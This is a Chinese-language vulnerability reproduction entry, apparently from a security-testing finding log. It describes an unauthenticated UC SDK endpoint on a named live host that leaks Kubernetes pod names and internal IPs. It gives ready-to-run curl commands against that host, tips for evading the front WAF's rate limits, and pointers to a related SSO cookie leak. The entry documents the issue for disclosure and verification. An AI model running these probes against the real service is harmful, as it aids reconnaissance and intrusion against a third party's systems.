# UC SDK /v0.9/ucsdk/proxy/getUserInfo 未认证回吐内部部署标识

## 前置条件
- 能直连 `uc.cn.ndhy.com:443`（HTTPS）；无需账号/Cookie/Authorization/SDP 身份头。
- **必须** `curl --noproxy '*'` 直连：经平台/企业 CONNECT 代理会 20s 超时 0 字节或 502（假阴性）。
- 请求间隔 ≥4s（前置 WAF 对高频给 410/405）。

## 指纹
- `/v0.9/ucsdk/proxy/` 命名空间下已知兄弟端点：`getComponenets`（匿名回 appId/配置）、`pullCookie`、`pushCookie`、`checkToken`；
- 响应带 `pinpoint-traceid` 头，body 是 JSONP 包装（`null({...})` 或回调名包裹）。

## 复现

### 1) 主判据
```bash
curl -sS --noproxy '*' -m 20 \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36' \
  -H 'Accept: */*' -D headers.txt \
  'https://uc.cn.ndhy.com/v0.9/ucsdk/proxy/getUserInfo' -o gui.json \
  -w '%{http_code} %{size_download}\n'
```
期望：`200 4505`（体量随实例略变），响应头含
`pinpoint-traceid: uc-personal-web-10.x.y.z^<ts>^<span>`。

body 关键结构示例（值为实测）：
```json
null({
  "content": {
    "response": {
      "allHeaders": [ ...,
        {"name":"Pinpoint-TraceID","value":"uc-personal-web-10.135.2.240^1788273898700^1725918"} ],
      "statusLine": {"protocolVersion":{"protocol":"HTTP","major":1,"minor":1},"statusCode":400},
      "entity": {"chunked":true,"content":{}}
    },
    "requestFailMsg": {
      "code": "UC/AUTH_INVALID_AUTHORIZATION",
      "host_id": "584e121f45cebf9e6dcb9c68-product-blue-4-79bd5dfb58-4pmd8",
      "message": "无效的Authorization认证头",
      "request_id": "179444872477150"
    },
    "statusCode": 400
  }
})
```
取标识：
```bash
grep -oE '"host_id":"[^"]+"' gui.json       # K8s Pod 名
grep -oE 'Pinpoint-TraceID[^,]*' gui.json    # 上游内部实例 IP
```

### 2) 身份头无关性验证
```bash
curl -sS --noproxy '*' -m 20 -A '<Chrome UA>' \
  -H 'SDP-USER-ID: 5' -H 'SDP-APP-ID: <任意公开appid>' -H 'auth-header-switch: 1' \
  'https://uc.cn.ndhy.com/v0.9/ucsdk/proxy/getUserInfo?user_id=5' -o gui2.json \
  -w '%{http_code} %{size_download}\n'
```
实测仍 200 / 4505B，`requestFailMsg.code` 仍为 `UC/AUTH_INVALID_AUTHORIZATION`，`host_id` 不变
→ 身份头不被采信，本泄露与鉴权绕过无关（不要误报成 unauthorized）。

### 3) 阴性对照
```bash
curl -sS --noproxy '*' -m 20 -A '<Chrome UA>' \
  'https://uc.cn.ndhy.com/v0.9/ucsdk/proxy/zzq31737basea' -o ctl.json \
  -w '%{http_code} %{size_download}\n'
```
期望 `404` + `{"code":"WAF/URI_NOT_FOUND","message":"No handler found for GET /v0.9/ucsdk/proxy/zzq31737basea..."}`
→ 排除通配 200，证明 `getUserInfo` 是真实 handler。

## 判据汇总（缺一不可）
1. 主请求 200，body 为 `null({...})` 包装而非 HTML 报错页；
2. `requestFailMsg.host_id` 形如 `<32hex>-<服务名>-<颜色>-<RS hash>-<pod 5 位>` = K8s Pod 名；
3. `allHeaders`/`Pinpoint-TraceID` 中出现 `10.x` 内网 IP = 上游实例；
4. 附 SDP/UC 身份头后 body 不变；
5. 随机路径 404。

## 失败/误判排查
| 现象 | 原因 | 处理 |
|---|---|---|
| 000 / 20s 超时 / 0 字节 | 出口不在 SDP 数据面准入名单，或走了 CONNECT 代理 | 换可回源出口、`--noproxy '*'`、必要时 `--resolve` 钉 IP |
| 502 / 空包 | 平台代理假阴性 | 不代表端点不存在，换出口重测 |
| 410 / 405 / 验证页 | 前置 WAF 频控 | 间隔 ≥4s，降速 |
| 401 / 404 或 body 无 `host_id`/`Pinpoint-TraceID` | 本结论不成立 | 记为 negative，别硬报 |

## 影响
- 泄露内部部署标识：K8s Pod 名、上游实例内网 IP、上游返回码、realm（`personal.uc.sdp.nd`）、
  以及服务端 HTTP 客户端响应对象结构（allHeaders/statusLine/entity）。
- 未回吐任何用户/租户业务数据（上游对该请求返回 400 `UC/AUTH_INVALID_AUTHORIZATION`）。
- 可辅助针对 `uc-personal-web` / K8s 命名空间的定向暴露面定位。

## 待证假设（勿当结论）
该端点是「按 Authorization 向内部 UC 服务转发」的代理实现；若转发目标可被
`SDP-APP-ID` / `UC-VORG-ID` 等头影响，则可能升级为服务端请求校验/身份转发问题。
本轮未证实。

## 同族条目
- `uc-sdk-pullcookie-jsonp-httponly-sso-cookie-leak-public-appi`（pullCookie 跨域回吐 HttpOnly SSO Cookie，critical）
- `uc-sdk-pushcookie-unauth-sso-cookie-write-domain-attribute-i`（pushCookie 未认证写 SSO Cookie）
